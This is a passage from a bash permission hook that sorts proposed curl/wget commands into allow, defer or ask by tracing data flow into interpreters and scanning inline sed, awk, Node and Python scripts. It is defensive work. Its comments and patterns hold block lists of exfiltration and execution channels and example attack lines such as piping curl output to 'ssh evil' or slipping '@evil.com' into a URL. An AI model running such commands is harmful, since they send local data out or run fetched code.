  if [ -n "$cv" ]; then
    case "$cv" in
      PATH|IFS|ENV|BASH_ENV|CDPATH|GLOBIGNORE|PS4|PROMPT_COMMAND|HISTFILE|HOME|SHELL|TMPDIR|LD_*|DYLD_*|BASH_*|GIT_*|XDG_*|CURL_*|SSL_*|NODE_*|PYTHON*|*[Pp][Rr][Oo][Xx][Yy]*) emit ask "$ASK_EXEC" ;;
    esac
    continue
  fi
  case "${seg%%[[:space:]]*}" in
    *=*)                             # VAR=val prefix: env hijack asks, else defer and judge the real program
      for a in $(printf '%s' "$seg" | grep -oE '^([A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*([[:space:]]+|$))+' | grep -oE '(^|[[:space:]])[A-Za-z_][A-Za-z0-9_]*=' | tr -d '= '); do
        hijack "$a" && emit ask "$ASK_EXEC"
      done
      soft
      seg=$(printf '%s' "$seg" | sed -E 's/^([A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*[[:space:]]+)+//')
      prog=${seg%%[[:space:]]*}; prog=${prog##*/} ;;
  esac
  case "$prog" in
    # read-only sed/awk, same gate the pipeline hook uses: defer on -i (in-place,
    # a local write), ask on -f (script from an unvetted file); the quoted script is scanned for
    # write/exec constructs before we allow (see the saw_sedawk block below).
    sed|awk|gawk|nawk)
      read -ra t <<< "$seg"
      kk=1
      while [ $kk -lt ${#t[@]} ]; do
        if [[ "${t[$kk]}" =~ ^-[A-Za-z]*f ]] || [[ "${t[$kk]}" =~ ^--file(=|$) ]]; then
          emit ask "$ASK_EXEC"
        fi
        if [[ "${t[$kk]}" =~ ^-[A-Za-z]*i ]] || [[ "${t[$kk]}" =~ ^--in-place(=|$) ]]; then
          soft
        fi
        kk=$((kk + 1))
      done
      saw_sedawk=1
      continue ;;
    # xmllint/tidy pretty-print on stdin; both can write with -o/--output.
    xmllint|tidy)
      printf '%s' "$seg" | grep -Eq '(^|[[:space:]])(-o|--output)([[:space:]]|=|$)' && soft
      continue ;;
    python|python2|python3|python[0-9].[0-9]|python[0-9].[0-9][0-9])
      # The stdin JSON pretty-printer is vouched on its own, flags and all.
      printf '%s' "$seg" | grep -Eq '^python[0-9.]*[[:space:]]+-m[[:space:]]+json\.tool([[:space:]]+--(indent|sort-keys|compact|no-ensure-ascii)([[:space:]]+[0-9]+)?)*[[:space:]]*$' && continue
      # Otherwise ONLY the inline `-c <script>` form is vetted (by the 4c scan).
      # Same precedent as node -e below: allow-readonly-python.sh already vouches
      # this exact shape standalone, but it bails on any pipeline, so reading a
      # localhost response through python could only ever ask. A script file,
      # -m, -i or bare `-` cannot be vetted: it is an unvetted interpreter, judged
      # by the data-flow check after this loop (ask if fed by curl, else defer).
      if py_inline "$seg"; then saw_python=1; py_segs="$py_segs"$'\n'"$seg"; continue; fi
      interp_segs="$interp_segs"$'\n'"$seg"; soft; continue ;;
    # `node -e '<script>'` is ALREADY covered by the user's Bash(node:*) allow
    # rule; this hook is the only thing that asks, purely because the node sits in
    # a curl pipeline. But a hook allow bypasses deny rules where a static allow
    # does not, so the vouch must be stricter than Bash(node:*): only the inline
    # -e/-p form, and only after the saw_node scan below clears the script. Script
    # files, -r preload and -i are unvetted interpreters (data-flow check below).
    node|nodejs)
      if node_inline "$seg"; then saw_node=1; node_segs="$node_segs"$'\n'"$seg"; continue; fi
      interp_segs="$interp_segs"$'\n'"$seg"; soft; continue ;;
  esac
  case "$safe" in
    *" $prog "*) ;;
    *)
      # `$word` at command position is a variable run as a command. A `$(curl)`
      # there was already asked in section 1; any other variable is opaque and
      # defers (`AB=/tmp/ab.sh; $AB eval ...` was a daily false ask).
      [ "${prog#\$}" != "$prog" ] && { soft; continue; }
      # xargs running an argument-as-data command (printf, basename...) is a
      # plain read-only companion; anything else it runs makes it an
      # unvetted interpreter for the data-flow check.
      if [ "$prog" = xargs ]; then
        xargs_risky "$seg" || continue
        interp_segs="$interp_segs"$'\n'"$seg"; soft; continue
      fi
      # An interpreter / shell / network tool as a companion is a clear risk ONLY
      # when fetched bytes can reach it; that is decided by the data-flow check
      # below. Here it is merely not vouched. (Until 2026-11-08 any such
      # companion asked outright; a 60-day audit found 34 asks, 33 approved,
      # mostly `node dev-server & sleep 4; curl localhost/...` smoke checks.)
      is_interp "$prog" && interp_segs="$interp_segs"$'\n'"$seg"
      soft ;;                        # unknown executable or writer: not vouched, defer
  esac
done <<< "$segs"

# (4a) data flow from curl into an unvetted interpreter -> ask. Two channels:
#   * a PIPELINE in which an interpreter stage comes after a curl/wget stage, or
#     after a stage holding a `$(curl ...)` placeholder (`echo "$(curl x)" | ssh`);
#     pipelines are re-split here because `segs` lost the |-vs-; distinction, and
#     the lifted substitution bodies are their own pipelines, so `$(curl x | sh)`
#     is judged the same way;
#   * a FILE: curl wrote a path (-o / >) and an unvetted interpreter segment names
#     that same path (`curl -o /tmp/a.py URL; python3 /tmp/a.py`).
# Vetted inline python -c / node -e stages are excluded: sections 4b/4c scan them.
# Write targets of the CURL segments only (cnoq): a companion's own log redirect
# (`node dev > /tmp/dev.log &`) is not a curl output and must not count.
wtargets=$(printf '%s' "$cnoq" | grep -oE '(-o|--output)[[:space:]]+[^[:space:]]+' | sed -E 's/^(-o|--output)[[:space:]]+//' | grep -v '^/dev/null$')
wtargets="$wtargets"$'\n'"$(printf '%s' "$cnoq" | sed -E 's/[12]?>>?[[:space:]]*\/dev\/null//g; s/[0-9]*>&[0-9-]+//g' | grep -oE '[0-9&]*>>?[[:space:]]*[^[:space:];&|<>]+' | sed -E 's/^[0-9&]*>>?[[:space:]]*//')"
names_wtarget() { # <segment> -> 0 when the segment mentions a curl write target
  local wt
  while IFS= read -r wt; do
    [ -z "$wt" ] && continue
    case " $1 " in *" $wt "*|*"=$wt "*) return 0 ;; esac
  done <<< "$wtargets"
  return 1
}
while IFS= read -r iseg; do
  [ -n "$iseg" ] && names_wtarget "$iseg" && emit ask "$ASK_EXEC"
done <<< "$interp_segs"
while IFS= read -r iseg; do
  [ -n "$iseg" ] && names_wtarget "$iseg" && py_fed=1
done <<< "$py_segs"
while IFS= read -r iseg; do
  [ -n "$iseg" ] && names_wtarget "$iseg" && node_fed=1
done <<< "$node_segs"
# Pipelines are rebuilt from the lexer FRAMES (frame 0 plus every lifted body)
# with quote CHARACTERS deleted but their content kept: noq would have erased a
# quoted `"$(curl x)"` placeholder along with its quotes, hiding the curl stage
# of `echo "$(curl x)" | ssh evil cat`. Quoted text at command position is rare
# and can only add an ask, never an allow.
flowsrc=$(printf '%s' "$frames" | tr -d "'\"" | tr '\001' '\n' \
  | sed -E 's/[12]?>>?[[:space:]]*\/dev\/null//g; s/[0-9]*>&[0-9-]+//g; s/&>[[:space:]]*\/dev\/null//g; s/[0-9]*<[[:space:]]*[^[:space:];&|]+//g' \
  | tr -d '(){}')
while IFS= read -r pl; do
  [ -z "$pl" ] && continue
  curl_seen=0
  while IFS= read -r st; do
    st=$(peel "$st")
    [ -z "$st" ] && continue
    if printf '%s' "$st" | grep -Eq '(^|[[:space:]=])\$(curl|wget)([[:space:]]|$)'; then
      curl_seen=1
      # the stage holding the placeholder consumes it; xargs there is judged by
      # what it runs (other interpreters asked in section 1 already)
      pp=$(printf '%s' "$st" | sed -E 's/^([A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*[[:space:]]+)+//'); pp=${pp%%[[:space:]]*}; pp=${pp##*/}
      [ "$pp" = xargs ] && xargs_risky "$st" && emit ask "$ASK_EXEC"
      continue
    fi
    st=$(printf '%s' "$st" | sed -E 's/^([A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*[[:space:]]+)+//')
    p=${st%%[[:space:]]*}; p=${p##*/}
    case "$p" in
      curl|wget) curl_seen=1; continue ;;
    esac
    [ "$curl_seen" -eq 1 ] || continue
    case "$p" in
      python|python2|python3|python[0-9].[0-9]|python[0-9].[0-9][0-9]) py_inline "$st" && py_fed=1 || emit ask "$ASK_EXEC" ;;
      node|nodejs) node_inline "$st" && node_fed=1 || emit ask "$ASK_EXEC" ;;
      xargs) xargs_risky "$st" && emit ask "$ASK_EXEC" ;;
      *) is_interp "$p" && emit ask "$ASK_EXEC" ;;
    esac
  done <<< "$(printf '%s' "$pl" | tr '|' '\n')"
done <<< "$(printf '%s' "$flowsrc" | sed -E 's/\|\||&&/;/g' | awk '{ gsub(/[;&]/, "\n"); print }')"

# sed/awk can hide a write or an exec inside their quoted script, which the flag
# check above cannot see. Scan every quoted string; over-bailing here only costs
# a prompt, while under-bailing would grant a hidden write.
# Skipped when the lexer failed: that command can never be allowed anyway
# (deferred), and on unparsed heredoc text this scan only turned a defer into a
# false ask; rawrisk already covers the textual risks there.
if [ "$saw_sedawk" -eq 1 ] && [ "$lex_ok" -eq 1 ]; then
  # Spans come from the lexer's frames (section 1), never the raw command. A raw
  # scan pairs quotes across nesting, and it also scanned text that is no script
  # at all: `echo "title: $(... | sed 's/x//') | h1"` read the echo label's ` | `
  # as a pipe inside a sed script and asked. Each frame has its substitutions
  # masked out, so its quotes pair exactly, and only frames that name sed/awk
  # anywhere are scanned (a frame without the word cannot run either). Newlines
  # inside a frame are \001, so a multi-line span stays whole and comes back
  # with SPACES for its newlines.
  # Only the quoted tokens that are ARGUMENTS of the sed/awk word are scanned:
  # the program word followed by any run of flags, VAR=value tokens and quoted
  # strings (so `-e 'p' -e 'w x'` and `-v OFS=, '{...}'` are both covered). A
  # frame-wide scan read `gh api --jq '.a | .b'` in the same frame as an awk
  # pipe and asked. If nothing adjacent is found (unquoted script, odd layout),
  # fall back to the frame-wide scan, so the change can only remove asks for
  # scripts that were never sed/awk's.
  sedframes=$(printf '%s\n' "$frames" | grep -E '(^|[^[:alnum:]_.-])(sed|awk|gawk|nawk)([^[:alnum:]_.-]|$)')
  # The surrounding quote characters are dropped so that `^` in the scan means
  # "start of script": kept, `sed -e 'w /tmp/x'` began with a quote, matched no
  # boundary and was vouched -- a silent write (found by the 2026-11-08 corpus;
  # same bug the pipeline hook had).
  scripts=$(printf '%s\n' "$sedframes" | grep -oE "(^|[^[:alnum:]_.-])(sed|awk|gawk|nawk)([[:space:]]+(-[A-Za-z]+|[A-Za-z_][A-Za-z0-9_]*=('[^']*'|\"[^\"]*\"|[^[:space:]]*)|'[^']*'|\"[^\"]*\"))+" | grep -oE "'[^']*'|\"[^\"]*\"" | tr '\001' ' ' | sed -E "s/^['\"]//; s/['\"]\$//")
  [ -z "$scripts" ] && scripts=$(printf '%s\n' "$sedframes" | grep -oE "'[^']*'|\"[^\"]*\"" | tr '\001' ' ' | sed -E "s/^['\"]//; s/['\"]\$//")
  printf '%s' "$scripts" | grep -Eq 'system[[:space:]]*\(|getline|fflush[[:space:]]*\(|close[[:space:]]*\(|ENVIRON|/dev/std(in|out|err)|print[a-z]*[^;{}]*[>|]|>>|[[:space:]]\|[[:space:]]' && emit ask "$ASK_EXEC"
  # s/// parsing skips ESCAPED delimiters: `s/https:\/\/host//` is one
  # substitution whose replacement is empty, not an `e` flag on `s/https:\//`.
  printf '%s' "$scripts" | grep -Eq '(^|[;{}!$/0-9]|[[:space:]])[[:space:]]*[wWrR][[:space:]]+[^[:space:];]|[0-9$][wWrR]/|(^|[;{}!$/0-9]|[[:space:]])[[:space:]]*e([[:space:]]|$)|s/([^/\\]|\\.)*/([^/\\]|\\.)*/[a-zA-Z0-9]*[we]|s\|([^|\\]|\\.)*\|([^|\\]|\\.)*\|[a-zA-Z0-9]*[we]' && emit ask "$ASK_EXEC"
fi

# (4b) vet an inline node script. Scanned against the RAW command, because noq has
# already discarded the quoted script — same precedent as allow-readonly-python.sh,
# and over-matching an innocent string only costs a prompt. Two layers: `require`
# is held to a literal read-only module whitelist (counted, so concatenated or
# computed forms fail), and the globals that need no require at all (fetch, eval,
# Function, constructor, process, globalThis) are refused outright. deny-secret-
# access strips quoted scripts before its own scan, so the secret-path check that
# hook would have done is repeated here.
if [ "$saw_node" -eq 1 ]; then
  # Flattened to one line so every pattern below can span the script's newlines;
  # `eval\n(x)` and `require(\n"child_process")` must not read as harmless.
  flat=$(printf '%s' "$cmd" | tr '\n' ' ')
  printf '%s' "$flat" | grep -q '`' && { node_script_risky && emit ask "$ASK_EXEC"; soft; }   # template literals rebuild blocked names, and the section-1 check cannot see inside a quoted script
  tot_req=$(printf '%s' "$flat" | grep -oE 'require[[:space:]]*\(' | wc -l | tr -d ' ')
  # The optional backslash accepts the escaped form a double-quoted shell argument
  # produces: node -e "...require(\"fs\")..." reaches this scan with the backslashes
  # still attached, and must not read as a non-whitelisted module.
  ok_req=$(printf '%s' "$flat" | grep -oE "require[[:space:]]*\([[:space:]]*\\\\?[\"'](fs|path|url|querystring|util|buffer|crypto|string_decoder|zlib)\\\\?[\"'][[:space:]]*\)" | wc -l | tr -d ' ')
  # A script that fails the scan is a clear risk only when curl FEEDS it (pipe or
  # written file, recorded in 4a); otherwise it is just not vouched: defer. The
  # secret-path check below stays a hard ask either way.
  node_fail() { [ "$node_fed" -eq 1 ] && node_script_risky && emit ask "$ASK_EXEC"; soft; }
  [ "$tot_req" -ne "$ok_req" ] && node_fail
  printf '%s' "$flat" | grep -Eq "$nd" && node_fail
  printf '%s' "$flat" | grep -Eq "$secret" && emit ask "$ASK_SECRET"
fi

# (4c) vet an inline python script. Same doctrine as the node scan: noq has
# already discarded the quoted script, so this runs on the RAW command, and
# over-matching an innocent string only costs a prompt. The blocklist is
# allow-readonly-python.sh's, MINUS sys.stdin / input() -- reading the piped
# response is the whole point here -- PLUS the introspection escapes a pipeline
# vouch must not miss (dunder walks, getattr, globals), because this hook's allow
# bypasses deny rules where that hook's blast radius is one standalone command.
# `os` is blocked as a bare token, not as `os.`, so `from os import system` is
# caught too; a leading boundary keeps `localhost` and `videos.mp4` from matching.
if [ "$saw_python" -eq 1 ]; then
  flat=$(printf '%s' "$cmd" | tr '\n' ' ')
  pd='subprocess|shutil|pickle|shelve|marshal|ctypes|importlib|__import__|execfile|runpy|tempfile|sqlite3'
  pd="$pd"'|socket|urllib|httplib|http\.client|http\.server|requests|httpx|aiohttp|ftplib|smtplib|poplib|imaplib|telnetlib|xmlrpc|webbrowser|paramiko'
  pd="$pd"'|(^|[^[:alnum:]_])(os|pty|ssl|dill|cffi|mmap|fcntl|environ)([^[:alnum:]_]|$)'
  pd="$pd"'|eval[[:space:]]*\(|exec[[:space:]]*\(|compile[[:space:]]*\(|getattr|setattr|delattr|globals[[:space:]]*\(|locals[[:space:]]*\(|vars[[:space:]]*\(|breakpoint|__[A-Za-z_]+__'
  pd="$pd"'|sys\.(modules|path|_getframe|settrace|setprofile|addaudithook|exc_info)'
  pd="$pd"'|\.write[[:space:]]*\(|\.writelines|\.write_text|\.write_bytes|\.truncate[[:space:]]*\(|\.unlink[[:space:]]*\(|\.rmdir[[:space:]]*\(|\.mkdir[[:space:]]*\(|\.rename[[:space:]]*\(|\.replace[[:space:]]*\(|\.touch[[:space:]]*\(|\.chmod[[:space:]]*\(|\.symlink_to|\.hardlink_to|\.rmtree'
  py_fail() { [ "$py_fed" -eq 1 ] && emit ask "$ASK_EXEC"; soft; }   # same rule as node_fail
  printf '%s' "$flat" | grep -Eq "$pd" && py_fail
  # open() in a write/append/exclusive/update mode. Anchored to the open( call,
  # not to any quoted token, so `d["a"]` is not read as mode 'a'. Read modes
  # carry no w|a|x|+, so open(p) and open(p,'r') pass. The optional backslash is
  # load-bearing, same as the node require() scan: a double-quoted shell argument
  # delivers the script as open(\"/tmp/o\",\"w\"), and without it the mode literal
  # fails to match and a WRITE reaches allow.
  printf '%s' "$flat" | grep -Eq "open[[:space:]]*\([^)]*\\\\?[\"'][rbtU]*[wax+][rwaxbt+U]*\\\\?[\"']" && py_fail
  printf '%s' "$flat" | grep -Eq "$secret" && emit ask "$ASK_SECRET"
fi

# (5) classify targets. Flag values are matched on the quote-stripped copy (noq)
# so `-H "X: localhost"` can't pose as the target, but a quoted URL vanishes from
# noq entirely — so whole-token quoted URLs are recovered from the raw command
# (a value with inner spaces, like a header, is not a whole-token URL). Then
# scheme-less loopback authorities are normalized to scheme form. Bare
# non-loopback hosts stay unmatched and fall through to the strict remote tier.
# A quoted URL counts only when it stands as an argument (preceded by start,
# whitespace or `=`): a URL inside a JSON body (`-d '["https://example.com"]'`)
# used to be read as a remote TARGET and pushed a localhost POST into the
# strict remote tier.
qurls=$(printf '%s' "$cmd" | grep -oE "(^|[[:space:]=])[\"'](https?://[^\"'[:space:]]+|(localhost|127\.0\.0\.1|\[::1\]|::1)(:[0-9]+)?(/[^\"'[:space:]]*)?)[\"']" | sed -E 's/^[[:space:]=]//' | tr -d "\"'")
cmd_urls=$(printf '%s' "$noq $qurls" | sed -E 's#(^|[[:space:]=(])(localhost|127\.0\.0\.1|\[::1\]|::1)#\1http://\2#g')
urls=$(printf '%s' "$cmd_urls" | grep -oE "https?://[^[:space:]\"'\`)|;&>]+")
remote=0
unknown=0                            # a target the hook cannot resolve: judged like remote, never allowed
[ -z "$urls" ] && { remote=1; unknown=1; }
while IFS= read -r u; do
  [ -z "$u" ] && continue
  rest=${u#*://}
  authority=${rest%%[/?#]*}
  # An expansion inside the authority could rewrite the host at runtime
  # (`http://localhost:3000$X` with X='@evil.com'), so it never counts as local.
  # Sole exception: a literal loopback host followed by `:$PORT`, where PORT was
  # assigned a bare integer earlier in this same command — then the expansion is
  # a number we have actually seen, and cannot introduce a userinfo `@`.
  case "$authority" in
    *'$'*)
      a=$(printf '%s' "$authority" | sed -E 's/\$\{([A-Za-z_][A-Za-z0-9_]*)\}/$\1/g')
      hostlit=${a%%:*}
      portref=${a#*:}
      [ "$portref" = "$a" ] && { remote=1; unknown=1; continue; }   # expansion is in the host, not the port
      case "$hostlit" in
        localhost|127.0.0.1|\[::1\]) ;;
        *) remote=1; unknown=1; continue ;;
      esac
      pv=$(printf '%s' "$portref" | sed -nE 's/^\$([A-Za-z_][A-Za-z0-9_]*)$/\1/p')
      [ -z "$pv" ] && { remote=1; unknown=1; continue; }            # `:$X/y`, `:${X:-3000}`, anything richer
      case "$numvars" in
        *" $pv "*) ;;
        *) remote=1; unknown=1; continue ;;                         # value not visible in this command
      esac ;;
  esac
  hostport=${authority##*@}          # strip user:pass@ -> real host
  case "$hostport" in
    \[*\]*) host=$(printf '%s' "$hostport" | sed -E 's/^\[([^]]*)\].*/\1/') ;;  # [::1]:port
    *)      host=${hostport%%:*} ;;
  esac
  case "$host" in
    localhost|127.0.0.1|::1) ;;       # ok
    *) remote=1 ;;                    # non-localhost host -> strict remote tier
  esac
done <<< "$urls"

if [ "$remote" -eq 0 ]; then
  [ "$tmpwrite" -eq 1 ] && finish "curl/wget targets only localhost; writes go to a literal /tmp scratch path and companions are read-only."
  finish "curl/wget targets only localhost, with no file writes and only read-only companions."
fi

# (6) strict remote tier: pure read-only probe to any host. Everything that
# could carry data OUT (request bodies, uploads, auth material, cookies, env
# expansion) or is a downloader-by-default (wget) falls back to ask.
# Flag checks run against cnoq — only the curl segments of the pipeline.
printf '%s' "$cmd" | grep -Eq '(^|[;&|(]|(^|[[:space:]])(do|then|else|if|elif|while|until)[[:space:]])[[:space:]]*wget([[:space:]]|$)' && soft   # wget writes files by default
[ "$tmpwrite" -eq 1 ] && soft                                      # scratch writes are a localhost-tier concession; a remote fetch landing on disk is a download, not a probe
[ "$total_subs" -ne 0 ] && soft                                         # other substitutions: not a probe, defer
[ "$argsubs" -ne 0 ] && emit ask "$ASK_OUT"                                   # a substituted value INSIDE a remote request carries local data out
printf '%s' "$nosq" | grep -q '\$' && soft                                          # other expansion: cannot vouch, defer
printf '%s' "$nosq" | grep -Eiq '\$\{?[A-Za-z0-9_]*(token|secret|passw|key|auth|cred|session|cookie|private|bearer|jwt|signature)' && emit ask "$ASK_OUT"   # secret-named env value sent out
if [ "$(printf '%s' "$cmd" | grep -oE '(^|[^[:alnum:]_./-])(curl|wget)[[:space:]]' | wc -l)" -eq 1 ] && printf '%s' "$cnoq" | grep -Eq '(^|[[:space:]])(-[sSLfkgG]*G[sSLfkgG]*|--get)([[:space:]]|$)' && ! printf '%s' "$cmd" | grep -q '@'; then
  cnoq=$(printf '%s' "$cnoq" | sed -E 's/(^|[[:space:]])--data-urlencode([[:space:]]|=|$)/ /g'); soft   # one curl, -G, no @file: a query string, so defer
fi
printf '%s' "$cnoq" | grep -Eq '(^|[[:space:]])(--data|--data-ascii|--data-binary|--data-raw|--data-urlencode|--form|--form-string|--form-escape|--json|--upload-file)([[:space:]]|=|$)' && emit ask "$ASK_OUT"
printf '%s' "$cnoq" | grep -Eq '(^|[[:space:]])(--user|--oauth2-bearer|--netrc|--netrc-file|--netrc-optional|--aws-sigv4|--cert|--key|--cookie|--cookie-jar)([[:space:]]|=|$)' && emit ask "$ASK_OUT"
printf '%s' "$cnoq" | grep -Eq '(^|[[:space:]])(--proxy|--preproxy|--connect-to|--resolve|--interface|--unix-socket|--abstract-unix-socket|--doh-url)([[:space:]]|=|$)' && emit ask "$ASK_OUT"   # rerouting a "read-only" probe
# short flags checked as clusters so glued forms (-sd, -su, -sb...) can't slip:
# d/F data, u auth, b/c cookies, E cert, x proxy. X needs its method inspected.
for cluster in $(printf '%s' "$cnoq" | grep -oE '(^|[[:space:]])-[A-Za-z]+' | sed -E 's/^[[:space:]]*-//'); do
  printf '%s' "$cluster" | grep -q '[dFubcExT]' && emit ask "$ASK_OUT"
  case "$cluster" in
    *X*) m=${cluster#*X}
         [ -z "$m" ] && m=$(printf '%s' "$cnoq" | sed -E "s/.*(^|[[:space:]])-[A-Za-z]*X[[:space:]]+([^[:space:]]+).*/\2/")
         case "$m" in GET|HEAD|get|head) ;; *) soft ;; esac ;;
  esac
done
xreq=$(printf '%s' "$cnoq" | grep -oE '(^|[[:space:]])--request([[:space:]]+|=)[^[:space:]]+' | sed -E 's/.*--request([[:space:]]+|=)//')
if [ -n "$xreq" ]; then
  while IFS= read -r m; do
    case "$m" in GET|HEAD|get|head) ;; *) soft ;; esac
  done <<< "$xreq"
fi
printf '%s' "$cmd" | grep -Eq '(^|[[:space:]])(-H|--header)([[:space:]]*=?[[:space:]]*)@' && emit ask "$ASK_OUT"   # header-from-file
printf '%s' "$cmd" | grep -Eq -- '--variable|--expand-' && emit ask "$ASK_OUT"                                     # curl templating can read env/files
printf '%s' "$cmd" | grep -Eiq 'authorization[: ]|x-api-key|api[-_]?key=|access_token=|client_secret=|bearer |cookie[: =]' && emit ask "$ASK_OUT"

[ "$unknown" -eq 1 ] && exit 0                                               # never vouch for a host we could not see
finish "curl is a read-only GET/HEAD probe: no data, auth, cookies, env expansion, or file writes."
